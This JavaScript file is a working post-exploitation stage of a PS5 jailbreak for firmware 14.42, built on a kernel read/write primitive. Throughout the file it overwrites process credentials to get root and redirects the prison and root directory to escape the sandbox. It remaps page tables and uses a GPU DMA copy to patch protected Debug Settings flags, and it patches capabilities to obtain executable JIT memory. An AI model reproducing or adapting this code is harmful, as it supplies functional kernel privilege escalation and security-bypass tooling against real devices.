// Root, Debug Settings, sandbox escape, and jitshm stage for firmware 14.42.
// Runs as a continuation on the kernel read/write bridge exposed by krw.js.

(function () {
  const PIPE_OPS_LINK_KVA = 0xffffffff8277f7d0n;
  const SEC_FLAGS_LINK_KVA = 0xffffffff81c94064n;
  const ALLPROC_LINK_KVA = 0xffffffff837c9ea0n;
  const PIDHASH_LINK_KVA = 0xffffffff837c9e30n;
  const PRISON0_LINK_KVA = 0xffffffff82e36fe0n;
  const VMID_TABLE_LINK_KVA = 0xffffffff83dea570n;
  const ROOTVNODE_FROM_ALLPROC = 0x881670n;

  const SYS_READ = 3;
  const SYS_WRITE = 4;
  const SYS_IOCTL = 54;
  const SYS_GETPID = 20;
  const SYS_GETUID = 24;
  const SYS_GETEUID = 25;
  const SYS_MINCORE = 78;
  const SYS_FCNTL = 92;
  const SYS_NANOSLEEP = 240;
  const SYS_MMAP = 477;
  const SYS_JITSHM_CREATE = 533;
  const SYS_JITSHM_ALIAS = 534;

  const BUF_READ_DST = 0x15400;
  const BUF_WRITE_SRC = 0x15b00;
  const BUF_SEC_PAGE = 0x14000;
  const MARK_OFFSET = 0x15e00;

  const PASS_VERDICT = 'ROOT_DEBUG_JIT_OK';

  const u32le = (b, o) => (b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)) >>> 0;
  const u64le = (b, o) => new DataView(b.buffer, b.byteOffset, b.byteLength).getBigUint64(o, true);
  const qwordsToBytes = (vals) => {
    const out = new Uint8Array(vals.length * 8);
    const dv = new DataView(out.buffer);
    vals.forEach((v, i) => dv.setBigUint64(i * 8, BigInt(v), true));
    return out;
  };
  const bytesEqual = (a, b) => {
    if (a.length !== b.length) return false;
    for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
    return true;
  };
  const allSentinel = (b) => {
    for (let i = 0; i < b.length; i++) if (b[i] !== 0x77) return false;
    return true;
  };
  const isKptr = (v) => v >> 48n === 0xffffn && (v & 7n) === 0n;

  function buildTasks(bridge) {
    bridge.resetTimerBudget();

    let stepResult = null;
    let opsSinceDrain = 6;
    let ucredAddr = 0n;
    const info = {};

    const sleepTask = () =>
      bridge.batchTask([{ sysno: SYS_NANOSLEEP, args: [bridge.stage.backing + 0xda80, 0, 0, 0, 0, 0] }]);

    const checkpoint = (tag) => {
      bridge.logNote('priv: ' + tag);
      try {
        const xhr = new XMLHttpRequest();
        xhr.open('POST', '/dump?id=priv_live&kind=result&part=0', false);
        xhr.send(JSON.stringify({ tag, info }));
      } catch (ignore_post) {}
    };

    const notifyTask = (text) =>
      bridge.batchTask(
        [{ fn: bridge.lkbBase + 0x49a0, args: [0, bridge.stage.backing + 0x14000, 0xc30, 0] }],
        {
          pre: () => {
            for (let i = 0; i < 0xc30; i++) bridge.stageRaw[0x14000 + i] = 0;
            bridge.stageView.setUint32(0x14010, 0xffffffff, true);
            bridge.stageView.setUint32(0x1402c, 1, true);
            const s = String(text).slice(0, 80);
            for (let i = 0; i < s.length; i++) {
              bridge.stageRaw[0x14000 + 0x2d + i] = s.charCodeAt(i) & 0x7f;
            }
          },
        },
      );

    const reportTask = (verdictLabel, excMsg) =>
      bridge.jsTask(() => {
        const pass = verdictLabel === PASS_VERDICT;
        info.verdict = verdictLabel;
        if (excMsg) info.excMsg = excMsg;
        window.Ps5Privilege.result = { ok: pass, verdict: verdictLabel, info };
        try {
          const xhr = new XMLHttpRequest();
          xhr.open('POST', `/dump?id=priv_${Date.now()}&kind=result&part=0`, false);
          xhr.send(JSON.stringify({ verdictLabel, info }));
        } catch (ignore_post) {}
        return { done: true, verdict: verdictLabel, kind: pass ? 'pass' : 'fail' };
      });

    //#region Kernel read/write and syscall helpers

    function* drainIfNeeded(force) {
      if (force || opsSinceDrain >= 6) {
        yield [
          bridge.batchTask([
            { sysno: SYS_READ, args: [bridge.pipeRfd(), bridge.scratchAddr() + 0x40000, 0x10000, 0, 0, 0] },
          ]),
        ];
        yield [
          bridge.jsTask(() => {
            bridge.setPipeWriteCount(0);
            opsSinceDrain = 0;
            return null;
          }),
        ];
      }
    }

    function* rawRead(kaddr, len, dstOff) {
      yield* drainIfNeeded(false);
      const pipeWriteCount = bridge.pipeWriteCount();
      bridge.setPipeWriteCount(pipeWriteCount + 1);
      opsSinceDrain++;
      const fakeFileKva = bridge.pipeBuf() + BigInt(pipeWriteCount * 0x400);
      const fakePipeKva = fakeFileKva + 0x200n;
      const slotEntryVa = bridge.slotEntryVa();
      const r = yield [
        bridge.batchTask(
          [{ sysno: SYS_WRITE, args: [bridge.pipeWfd(), bridge.stage.backing + 0x15000, 0x400] }],
          {
            pre: () => bridge.buildFakePayload(0x15000, fakePipeKva, kaddr, false, len),
          },
        ),
        bridge.writeSlotFastTask(slotEntryVa, fakeFileKva),
        bridge.jsTask(() => {
          for (let i = 0; i < len; i++) bridge.stageRaw[dstOff + i] = 0x77;
          return null;
        }),
        bridge.batchTask([
          { sysno: SYS_READ, args: [bridge.hitFd(), bridge.stage.backing + dstOff, len, 0, 0, 0] },
        ]),
        bridge.jsTask(() => {
          const bytes = new Uint8Array(len);
          for (let i = 0; i < len; i++) bytes[i] = bridge.stageRaw[dstOff + i];
          stepResult = { bytes, all77: allSentinel(bytes) };
          return null;
        }),
      ];
      return r;
    }

    function* rawWrite(kaddr, arr) {
      yield* drainIfNeeded(false);
      const pipeWriteCount = bridge.pipeWriteCount();
      bridge.setPipeWriteCount(pipeWriteCount + 1);
      opsSinceDrain++;
      const fakeFileKva = bridge.pipeBuf() + BigInt(pipeWriteCount * 0x400);
      const fakePipeKva = fakeFileKva + 0x200n;
      const slotEntryVa = bridge.slotEntryVa();
      const r = yield [
        bridge.batchTask(
          [{ sysno: SYS_WRITE, args: [bridge.pipeWfd(), bridge.stage.backing + 0x15000, 0x400] }],
          {
            pre: () => bridge.buildFakePayload(0x15000, fakePipeKva, kaddr, true, arr.length),
          },
        ),
        bridge.writeSlotFastTask(slotEntryVa, fakeFileKva),
        bridge.jsTask(() => {
          for (let i = 0; i < arr.length; i++) bridge.stageRaw[BUF_WRITE_SRC + i] = arr[i];
          return null;
        }),
        bridge.batchTask([
          {
            sysno: SYS_WRITE,
            args: [bridge.hitFd(), bridge.stage.backing + BUF_WRITE_SRC, arr.length, 0, 0, 0],
          },
        ]),
        bridge.jsTask(() => {
          stepResult = { ok: true };
          return null;
        }),
      ];
      return r;
    }

    function* readVerified(kaddr, len, dstOff, pred) {
      for (let att = 0; att < 3; att++) {
        const r = yield* rawRead(kaddr, len, dstOff);
        if (r && !r.all77 && (!pred || pred(r.bytes))) return r;
      }
      return null;
    }

    function* writeVerified(kaddr, arr) {
      for (let att = 0; att < 3; att++) {
        yield* rawWrite(kaddr, arr);
        const r = yield* rawRead(kaddr, arr.length, BUF_READ_DST);
        if (r && !r.all77 && bytesEqual(r.bytes, arr)) return true;
      }
      return false;
    }

    function* callSyscall(sysno, args, minFrames) {
      for (let att = 0; att < 5; att++) {
        let result = null;
        yield [
          bridge.sysTask(
            sysno,
            args,
            (t) => {
              result = { ok: t.ok, val: Number(BigInt.asIntN(64, t.result)) };
            },
            null,
            false,
            minFrames || 3,
          ),
        ];
        if (result && result.ok) return result.val;
        yield [sleepTask()];
      }
      throw new Error('SYSCALL_CAPTURE_FAIL_' + sysno);
    }

    const dmaCopyPageTask = (srcVa, dstVa, byteLen) => {
      const t = bridge.batchTask([], {});
      t.pre = () => {
        const cmdP = 0x600000000;
        const backing = bridge.stage.backing;
        bridge.putU32(0x10000, 0xc0055002);
        bridge.putU32(0x10004, 0x8c00c000);
        bridge.putU32(0x10008, srcVa % 4294967296);
        bridge.putU32(0x1000c, Math.floor(srcVa / 4294967296));
        bridge.putU32(0x10010, dstVa % 4294967296);
        bridge.putU32(0x10014, Math.floor(dstVa / 4294967296));
        bridge.putU32(0x10018, byteLen);
        bridge.putU32(0x15900, 0xc0023f00);
        bridge.putU32(0x15904, cmdP % 4294967296);
        bridge.putU32(0x15908, Math.floor(cmdP / 4294967296));
        bridge.putU32(0x1590c, 7);
        bridge.putU32(0x15940, 0);
        bridge.putU32(0x15944, 1);
        bridge.putQ(0x15948, backing + 0x15900);
        t.ops = [
          { fn: bridge.memcpyAddr, args: [cmdP, backing + 0x10000, 0x1c] },
          { sysno: SYS_IOCTL, args: [bridge.gcFd(), 0xc0108102, backing + 0x15940, 0, 0, 0] },
          { sysno: SYS_NANOSLEEP, args: [backing + 0xda80, 0, 0, 0, 0, 0] },
          { sysno: SYS_NANOSLEEP, args: [backing + 0xda80, 0, 0, 0, 0, 0] },
        ];
      };
      return t;
    };

    //#endregion

    //#region jitshm RWX / RX executable memory verification

    function* callSysRetry(sysno, args, minFrames) {
      for (let att = 0; att < 3; att++) {
        let result = null;
        yield [
          bridge.sysTask(
            sysno,
            args,
            (t) => {
              result = { ok: t.ok, val: Number(BigInt.asIntN(64, t.result)) };
            },
            null,
            false,
            minFrames || 3,
          ),
        ];
        if (result && result.ok) return result.val;
        yield [sleepTask()];
      }
      return -1;
    }

    function* checkFdValid(fd) {
      if (!(fd >= 3 && fd < 4090)) return false;
      const fl = yield* callSyscall(SYS_FCNTL, [fd, 1, 0, 0, 0, 0], 2);
      return fl !== 9;
    }

    function* mapJitShared(fd, prot) {
      for (let att = 0; att < 4; att++) {
        let mappedVa = 0;
        yield [
          bridge.sysTask(
            SYS_MMAP,
            [0, 0x4000, prot, 1, fd, 0],
            (t) => {
              if (t.ok) mappedVa = Number(BigInt.asUintN(64, t.result));
            },
            null,
            false,
            3,
          ),
        ];
        if (mappedVa > 0x100000000 && mappedVa < 0x800000000000 && mappedVa % 4096 === 0) {
          return mappedVa;
        }
        yield [sleepTask()];
      }
      return 0;
    }

    function* verifyJitDescriptors(jitInfo, tag) {
      const execFd = yield* callSyscall(SYS_JITSHM_CREATE, [0, 0x4000, 7, 0, 0, 0], 3);
      const okCreate = yield* checkFdValid(execFd);
      jitInfo['create_fd_' + tag] = execFd;
      jitInfo['create_ok_' + tag] = okCreate;
      if (!okCreate) return false;

      const aliasFd = yield* callSyscall(SYS_JITSHM_ALIAS, [execFd, 3, 0, 0, 0, 0], 3);
      const okAlias = yield* checkFdValid(aliasFd);
      jitInfo['alias_fd_' + tag] = aliasFd;
      jitInfo['alias_ok_' + tag] = okAlias;
      if (!okAlias) return false;

      const rxVa = yield* mapJitShared(execFd, 5);
      const rwVa = yield* mapJitShared(aliasFd, 3);
      jitInfo['rx_va_' + tag] = rxVa ? '0x' + rxVa.toString(16) : '0';
      jitInfo['rw_va_' + tag] = rwVa ? '0x' + rwVa.toString(16) : '0';
      if (!rxVa || !rwVa) return false;

      yield [
        bridge.jsTask(() => {
          for (let i = 0; i < 16; i++) {
            bridge.stageRaw[0xdb50 + i] = 0x55;
            bridge.stageRaw[0xdb60 + i] = 0x55;
          }
          return null;
        }),
      ];
      yield [
        bridge.batchTask([
          { sysno: SYS_MINCORE, args: [rxVa, 0x4000, bridge.stage.backing + 0xdb50, 0, 0, 0] },
          { sysno: SYS_MINCORE, args: [rwVa, 0x4000, bridge.stage.backing + 0xdb60, 0, 0, 0] },
        ]),
      ];

      // movabs rax, 0x1122334455667788 ; mov [rdi], rax ; ret
      const stub = [0x48, 0xb8, 0x88, 0x77, 0x66, 0x55, 0x44, 0x33, 0x22, 0x11, 0x48, 0x89, 0x07, 0xc3];
      yield [
        bridge.jsTask(() => {
          for (let i = 0; i < 0x40; i++) bridge.stageRaw[0x15e40 + i] = 0;
          for (let i = 0; i < stub.length; i++) bridge.stageRaw[0x15e40 + i] = stub[i];
          bridge.putQ(MARK_OFFSET, 0n);
          return null;
        }),
      ];
      yield [
        bridge.batchTask([
          { fn: bridge.memcpyAddr, args: [rwVa, bridge.stage.backing + 0x15e40, stub.length] },
          { fn: rxVa, args: [bridge.stage.backing + MARK_OFFSET] },
        ]),
      ];

      const marker = bridge.q64at(MARK_OFFSET);
      jitInfo['marker_' + tag] = '0x' + marker.toString(16);
      jitInfo['exec_ok_' + tag] = marker === 0x1122334455667788n;
      return marker === 0x1122334455667788n;
    }

    function* runJitProgram(jitInfo) {
      let ok = yield* verifyJitDescriptors(jitInfo, 'root');
      if (ok) return true;

      jitInfo.attr_step = true;
      const atR = yield* readVerified(ucredAddr + 0x80n, 4, BUF_READ_DST);
      if (atR) {
        const ab = new Uint8Array(atR.bytes);
        ab[2] |= 0x80;
        ab[3] |= 0x80;
        jitInfo.attr_patched = yield* writeVerified(ucredAddr + 0x80n, ab);
      }
      ok = yield* verifyJitDescriptors(jitInfo, 'attr');
      if (ok) return true;

      jitInfo.caps_step = true;
      jitInfo.caps_patched = yield* writeVerified(
        ucredAddr + 0x60n,
        qwordsToBytes([0xffffffffffffffffn, 0xffffffffffffffffn]),
      );
      ok = yield* verifyJitDescriptors(jitInfo, 'caps');
      if (ok) return true;

      jitInfo.auth_step = true;
      jitInfo.auth_patched = yield* writeVerified(ucredAddr + 0x58n, qwordsToBytes([0x4800000000000007n]));
      return yield* verifyJitDescriptors(jitInfo, 'auth');
    }

    //#endregion

    //#region Root credentials, Debug Settings flags, and sandbox escape program

    function* patchDebugSettings(slide, vmspaceAddr) {
      const secAddr = SEC_FLAGS_LINK_KVA + slide;
      const pageOff = Number(secAddr & 0xfffn);
      const sfPageR = yield* readVerified(secAddr & ~0xfffn, 0x1000, BUF_SEC_PAGE, (b) => {
        const v0 = u64le(b, pageOff),
          v1 = u64le(b, pageOff + 8);
        return (
          v0 !== 0n && v0 !== 0x7777777777777777n && v0 !== 0xffffffffffffffffn && v1 !== 0x7777777777777777n
        );
      });
      if (!sfPageR) {
        info.debugErr = 'sec page read failed';
        return false;
      }

      const pageBytes = new Uint8Array(sfPageR.bytes);
      const pgDv = new DataView(pageBytes.buffer);
      const preSf = pgDv.getBigUint64(pageOff, true),
        preT = pgDv.getBigUint64(pageOff + 8, true);
      const preQa = pgDv.getBigUint64(pageOff + 0x24, true),
        preUt = pgDv.getBigUint64(pageOff + 0x88, true);
      info.preSf = '0x' + preSf.toString(16);
      const newSf = preSf | 0x14n,
        newT = (preT & ~0xff00n) | 0x8200n,
        newQa = preQa | (0x103n << 8n),
        newUt = preUt | (1n << 32n);
      pgDv.setBigUint64(pageOff + 0x00, newSf, true);
      pgDv.setBigUint64(pageOff + 8, newT, true);
      pgDv.setBigUint64(pageOff + 0x24, newQa, true);
      pgDv.setBigUint64(pageOff + 0x88, newUt, true);

      const pmR = yield* readVerified(vmspaceAddr + 0x308n, 16, BUF_READ_DST);
      const pmPml4 = pmR ? u64le(pmR.bytes, 0) : 0n,
        pmCr3 = pmR ? u64le(pmR.bytes, 8) : 0n;
      const dmap = BigInt.asUintN(64, pmPml4 - pmCr3);
      info.dmap = '0x' + dmap.toString(16);

      let secPhys = 0n;
      const pMask = 0x000ffffffffff000n,
        p2mMask = 0x000fffffffe00000n,
        p1gMask = 0x000fffffc0000000n;
      const idx4 = Number((secAddr >> 39n) & 0x1ffn),
        idx3 = Number((secAddr >> 30n) & 0x1ffn),
        idx2 = Number((secAddr >> 21n) & 0x1ffn),
        idx1 = Number((secAddr >> 12n) & 0x1ffn);
      const e4R = isKptr(pmPml4)
        ? yield* readVerified(pmPml4 + BigInt(idx4 * 8), 8, BUF_READ_DST, (b) => (u64le(b, 0) & 1n) !== 0n)
        : null;
      const e4 = e4R ? u64le(e4R.bytes, 0) : 0n;
      const e3R = e4
        ? yield* readVerified(
            dmap + (e4 & pMask) + BigInt(idx3 * 8),
            8,
            BUF_READ_DST,
            (b) => (u64le(b, 0) & 1n) !== 0n,
          )
        : null;
      const e3 = e3R ? u64le(e3R.bytes, 0) : 0n;
      if (e3 && (e3 & 0x80n) !== 0n) secPhys = (e3 & p1gMask) | (secAddr & 0x3fffffffn);
      else if (e3) {
        const e2R = yield* readVerified(
          dmap + (e3 & pMask) + BigInt(idx2 * 8),
          8,
          BUF_READ_DST,
          (b) => (u64le(b, 0) & 1n) !== 0n,
        );
        const e2 = e2R ? u64le(e2R.bytes, 0) : 0n;
        if (e2 && (e2 & 0x80n) !== 0n) secPhys = (e2 & p2mMask) | (secAddr & 0x1fffffn);
        else if (e2) {
          const e1R = yield* readVerified(
            dmap + (e2 & pMask) + BigInt(idx1 * 8),
            8,
            BUF_READ_DST,
            (b) => (u64le(b, 0) & 1n) !== 0n,
          );
          const e1 = e1R ? u64le(e1R.bytes, 0) : 0n;
          if (e1) secPhys = (e1 & pMask) | (secAddr & 0xfffn);
        }
      }
      info.sfPhys = '0x' + secPhys.toString(16);

      const copyVa = BigInt(bridge.cmdVa() + 0x20000);
      info.copyVa = '0x' + copyVa.toString(16);
      const gpPtrMask = 0x0000ffffffffffc0n,
        gpLeafMask = 0xfffffff000n;
      const goodP = (x) => x > 0n && x < 0x4000000000n;
      let leafAddr = 0n,
        origLeaf = 0n,
        chosenVmid = -1;
      const vmOrder = [6, 5, 7, 4, 8, 3, 9, 2, 10, 1, 11, 12, 13, 14];
      for (let vi = 0; vi < vmOrder.length; vi++) {
        const vmc = vmOrder[vi];
        const rec = VMID_TABLE_LINK_KVA + slide + BigInt(vmc) * 0x100n;
        const recR = yield* readVerified(rec + 0x30n, 16, BUF_READ_DST, (b) => isKptr(u64le(b, 8)));
        const vr = recR ? u64le(recR.bytes, 8) : 0n;
        if (!isKptr(vr)) continue;
        const i39 = Number((copyVa >> 39n) & 0x1ffn),
          i30 = Number((copyVa >> 30n) & 0x1ffn),
          i21 = Number((copyVa >> 21n) & 0x1ffn),
          i8 = Number((copyVa >> 13n) & 0xffn);
        const e39R = yield* readVerified(
          vr + BigInt(i39 * 8),
          8,
          BUF_READ_DST,
          (b) => (u64le(b, 0) & 1n) !== 0n,
        );
        if (!e39R) continue;
        const p30 = u64le(e39R.bytes, 0) & gpPtrMask;
        if (!goodP(p30)) continue;
        const e30R = yield* readVerified(
          dmap + p30 + BigInt(i30 * 8),
          8,
          BUF_READ_DST,
          (b) => (u64le(b, 0) & 1n) !== 0n,
        );
        if (!e30R) continue;
        const p21 = u64le(e30R.bytes, 0) & gpPtrMask;
        if (!goodP(p21)) continue;
        const e21R = yield* readVerified(
          dmap + p21 + BigInt(i21 * 8),
          8,
          BUF_READ_DST,
          (b) => (u64le(b, 0) & 1n) !== 0n,
        );
        if (!e21R) continue;
        const lTbl = u64le(e21R.bytes, 0) & gpPtrMask;
        if (!goodP(lTbl)) continue;
        const lA = dmap + lTbl + 0x800n + BigInt(i8 * 8);
        const lR = yield* readVerified(
          lA,
          8,
          BUF_READ_DST,
          (b) => (u64le(b, 0) & 1n) !== 0n && (u64le(b, 0) & 0xfffffff000n) !== 0n,
        );
        if (lR) {
          leafAddr = lA;
          origLeaf = u64le(lR.bytes, 0);
          chosenVmid = vmc;
          break;
        }
      }
      info.vmid = chosenVmid;
      info.origLeaf = '0x' + origLeaf.toString(16);
      info.leafAddr = '0x' + leafAddr.toString(16);

      if (origLeaf === 0n || leafAddr === 0n || secPhys === 0n) return false;

      const newLeaf = (origLeaf & ~gpLeafMask) | (secPhys & gpLeafMask);
      const leafPatched = yield* writeVerified(leafAddr, qwordsToBytes([newLeaf]));
      if (!leafPatched) return false;

      const dmaSrcVa = bridge.cmdVa() + 0x18000;
      yield [
        bridge.jsTask(() => {
          for (let i = 0; i < 0x1000; i++) bridge.stageRaw[BUF_SEC_PAGE + i] = pageBytes[i];
          return null;
        }),
      ];
      yield [
        bridge.batchTask([
          { fn: bridge.memcpyAddr, args: [dmaSrcVa, bridge.stage.backing + BUF_SEC_PAGE, 0x1000] },
        ]),
      ];
      yield [dmaCopyPageTask(dmaSrcVa, Number(copyVa), 0x1000)];
      const leafRestored = yield* writeVerified(leafAddr, qwordsToBytes([origLeaf]));
      info.leafRestored = leafRestored;

      const sfRb = yield* readVerified(secAddr, 0x90, BUF_READ_DST);
      return (
        !!sfRb &&
        u64le(sfRb.bytes, 0) === newSf &&
        u64le(sfRb.bytes, 8) === newT &&
        u64le(sfRb.bytes, 0x24) === newQa &&
        u64le(sfRb.bytes, 0x88) === newUt
      );
    }

    function* privilegeProgram() {
      const slide = bridge.pipeOps() - PIPE_OPS_LINK_KVA;
      const allprocAddr = ALLPROC_LINK_KVA + slide;
      const rootvnodeAddr = allprocAddr + ROOTVNODE_FROM_ALLPROC;
      info.slide = '0x' + slide.toString(16);
      if (!bridge.krReadOk() || !bridge.krWriteOk() || (slide & 0xfffn) !== 0n) return 'PRIV_FAIL_SLIDE';

      const ourPid = yield* callSyscall(SYS_GETPID, [0, 0, 0, 0, 0, 0], 3);
      const preGetuid = yield* callSyscall(SYS_GETUID, [0, 0, 0, 0, 0, 0], 3);
      info.ourPid = ourPid;
      info.preGetuid = preGetuid;
      checkpoint('pid=' + ourPid + ' uid=' + preGetuid);
      if (!(ourPid > 0 && ourPid < 0x100000)) return 'PRIV_ABORT_PID';

      const selfTestR = yield* readVerified(
        bridge.pipeBuf(),
        16,
        BUF_READ_DST,
        (b) => u64le(b, 0) === bridge.pipeBuf() + 0x200n && u64le(b, 8) === bridge.pipeOps(),
      );
      if (!selfTestR) return 'PRIV_ABORT_SELFTEST';

      let ourProc = 0n;
      const ph = yield* readVerified(PIDHASH_LINK_KVA + slide, 16, BUF_READ_DST, (b) => {
        const m = u64le(b, 0);
        return m > 0n && m < 0x100000n && (m & (m + 1n)) === 0n && isKptr(u64le(b, 8));
      });
      if (ph) {
        const pMask = u64le(ph.bytes, 0),
          phash = u64le(ph.bytes, 8);
        const bucket = BigInt.asUintN(64, phash + (BigInt(ourPid) & pMask) * 8n);
        const bk = yield* readVerified(bucket, 8, BUF_READ_DST);
        let cp = bk ? u64le(bk.bytes, 0) : 0n;
        for (let st = 0; st < 10 && isKptr(cp) && !isKptr(ourProc); st++) {
          const prB = yield* readVerified(cp + 0xb8n, 16, BUF_READ_DST);
          if (!prB) break;
          if (u32le(prB.bytes, 4) === ourPid) {
            ourProc = cp;
            break;
          }
          const nx = u64le(prB.bytes, 8);
          if (!isKptr(nx) || nx === cp) break;
          cp = nx;
        }
      }
      if (!isKptr(ourProc)) {
        const ah = yield* readVerified(allprocAddr, 8, BUF_READ_DST, (b) => isKptr(u64le(b, 0)));
        let curPtr = ah ? u64le(ah.bytes, 0) : 0n;
        for (let st = 0; st < 55 && isKptr(curPtr) && !isKptr(ourProc); st++) {
          const pb = yield* readVerified(curPtr, 0x208, BUF_READ_DST, (b) => {
            const ph2 = u32le(b, 0xbc),
              nx2 = u64le(b, 0);
            return ph2 < 0x100000 && (isKptr(nx2) || nx2 === 0n);
          });
          if (!pb) break;
          if (u32le(pb.bytes, 0xbc) === ourPid) {
            ourProc = curPtr;
            break;
          }
          const nx = u64le(pb.bytes, 0);
          if (!isKptr(nx) || nx === curPtr) break;
          curPtr = nx;
        }
      }
      info.ourProc = '0x' + ourProc.toString(16);
      checkpoint('proc=' + info.ourProc);
      if (!isKptr(ourProc)) return 'PRIV_ABORT_PROC_NOT_FOUND';

      const procInfoR = yield* readVerified(
        ourProc + 0x40n,
        0x1d0,
        BUF_READ_DST,
        (b) => isKptr(u64le(b, 0)) && isKptr(u64le(b, 8)),
      );
      if (!procInfoR) return 'PRIV_ABORT_PROC_READ';
      const ourUcred = u64le(procInfoR.bytes, 0),
        ourFdDesc = u64le(procInfoR.bytes, 8),
        ourVmspace = u64le(procInfoR.bytes, 0x1c0);
      ucredAddr = ourUcred;
      info.ucred = '0x' + ourUcred.toString(16);

      const ucPreR = yield* readVerified(
        ourUcred,
        0x88,
        BUF_READ_DST,
        (b) =>
          u32le(b, 4) === preGetuid && u32le(b, 0x10) > 0 && u32le(b, 0x10) < 1024 && isKptr(u64le(b, 0x30)),
      );
      if (!ucPreR) return 'PRIV_ABORT_UCRED_VERIFY';
      const origPrison = u64le(ucPreR.bytes, 0x30);

      let rootPatchOk = true;
      rootPatchOk = (yield* writeVerified(ourUcred + 4n, new Uint8Array(12))) && rootPatchOk;
      rootPatchOk = (yield* writeVerified(ourUcred + 0x14n, new Uint8Array(8))) && rootPatchOk;
      const ucPostR = yield* readVerified(ourUcred + 4n, 0x84, BUF_READ_DST);
      const uidAfter = yield* callSyscall(SYS_GETUID, [0, 0, 0, 0, 0, 0], 3);
      const euidAfter = yield* callSyscall(SYS_GETEUID, [0, 0, 0, 0, 0, 0], 3);
      const rbUid = ucPostR ? u32le(ucPostR.bytes, 0) : -1;
      const rootOk = rootPatchOk && rbUid === 0 && uidAfter === 0 && euidAfter === 0;
      info.rootOk = rootOk;
      info.getuid = uidAfter;
      info.geteuid = euidAfter;
      checkpoint('root ok=' + rootOk);

      const debugOk = rootOk ? yield* patchDebugSettings(slide, ourVmspace) : false;
      info.debugOk = debugOk;
      checkpoint('debug ok=' + debugOk);

      let prison0Use = 0n;
      const origPrInfo = yield* readVerified(origPrison + 0x10n, 8, BUF_READ_DST);
      if (
        origPrInfo &&
        u32le(origPrInfo.bytes, 0) === 0 &&
        u32le(origPrInfo.bytes, 4) > 0 &&
        u32le(origPrInfo.bytes, 4) < 0x100000
      ) {
        prison0Use = origPrison;
      } else {
        const p0Cand = PRISON0_LINK_KVA + slide;
        const prR = yield* readVerified(p0Cand + 0x10n, 8, BUF_READ_DST);
        if (prR && u32le(prR.bytes, 0) === 0 && u32le(prR.bytes, 4) > 0 && u32le(prR.bytes, 4) < 0x100000) {
          prison0Use = p0Cand;
        }
      }
      let prisonOk = false;
      if (prison0Use && prison0Use === origPrison) prisonOk = true;
      else if (prison0Use) prisonOk = yield* writeVerified(ourUcred + 0x30n, qwordsToBytes([prison0Use]));

      let fdRootOk = false;
      const rvR = yield* readVerified(rootvnodeAddr, 8, BUF_READ_DST, (b) => isKptr(u64le(b, 0)));
      const rootvp = rvR ? u64le(rvR.bytes, 0) : 0n;
      if (isKptr(rootvp) && isKptr(ourFdDesc)) {
        const fdPre = yield* readVerified(ourFdDesc + 0x10n, 16, BUF_READ_DST);
        if (fdPre) fdRootOk = yield* writeVerified(ourFdDesc + 0x10n, qwordsToBytes([rootvp, rootvp]));
      }
      const rbPrisonR = yield* readVerified(ourUcred + 0x30n, 8, BUF_READ_DST);
      const rbPrison = rbPrisonR ? u64le(rbPrisonR.bytes, 0) : 0n;
      const sandboxOk = prisonOk && fdRootOk && (prison0Use === 0n || rbPrison === prison0Use);
      info.sandboxOk = sandboxOk;
      checkpoint('sandbox ok=' + sandboxOk);

      let jitOk = false;
      if (rootOk) {
        const jitInfo = {};
        info.jit = jitInfo;
        jitOk = yield* runJitProgram(jitInfo);
      }
      info.jitOk = jitOk;

      if (rootOk && debugOk && sandboxOk && jitOk) return PASS_VERDICT;
      return `PRIV_PARTIAL_R${rootOk ? 1 : 0}_D${debugOk ? 1 : 0}_S${sandboxOk ? 1 : 0}_J${jitOk ? 1 : 0}`;
    }

    //#endregion

    const privilegeGenerator = privilegeProgram();
    let finished = false;
    const pump = bridge.jsTask(() => {
      if (finished) return null;
      try {
        const outArg = stepResult;
        stepResult = null;
        const r = privilegeGenerator.next(outArg);
        if (r.done) {
          finished = true;
          const label = typeof r.value === 'string' ? r.value : 'PRIV_UNKNOWN';
          const fin = [];
          if (bridge.slotEntryVa()) fin.push(bridge.restoreSlotTask());
          fin.push(bridge.makeDisarmTask(), notifyTask(label), reportTask(label));
          bridge.spliceNext(fin);
        } else {
          const arr = Array.isArray(r.value) ? r.value : r.value ? [r.value] : [];
          bridge.spliceNext([...arr, pump]);
        }
      } catch (e) {
        finished = true;
        const msg = String((e && e.stack) || e).slice(0, 200);
        bridge.logNote('priv exception: ' + msg);
        const fin = [];
        if (bridge.slotEntryVa()) fin.push(bridge.restoreSlotTask());
        fin.push(bridge.makeDisarmTask(), notifyTask('PRIV_EXC'), reportTask('PRIV_EXC', msg));
        bridge.spliceNext(fin);
      }
      return null;
    });

    return [pump];
  }

  window.Ps5Privilege = { buildTasks, result: null };
})();
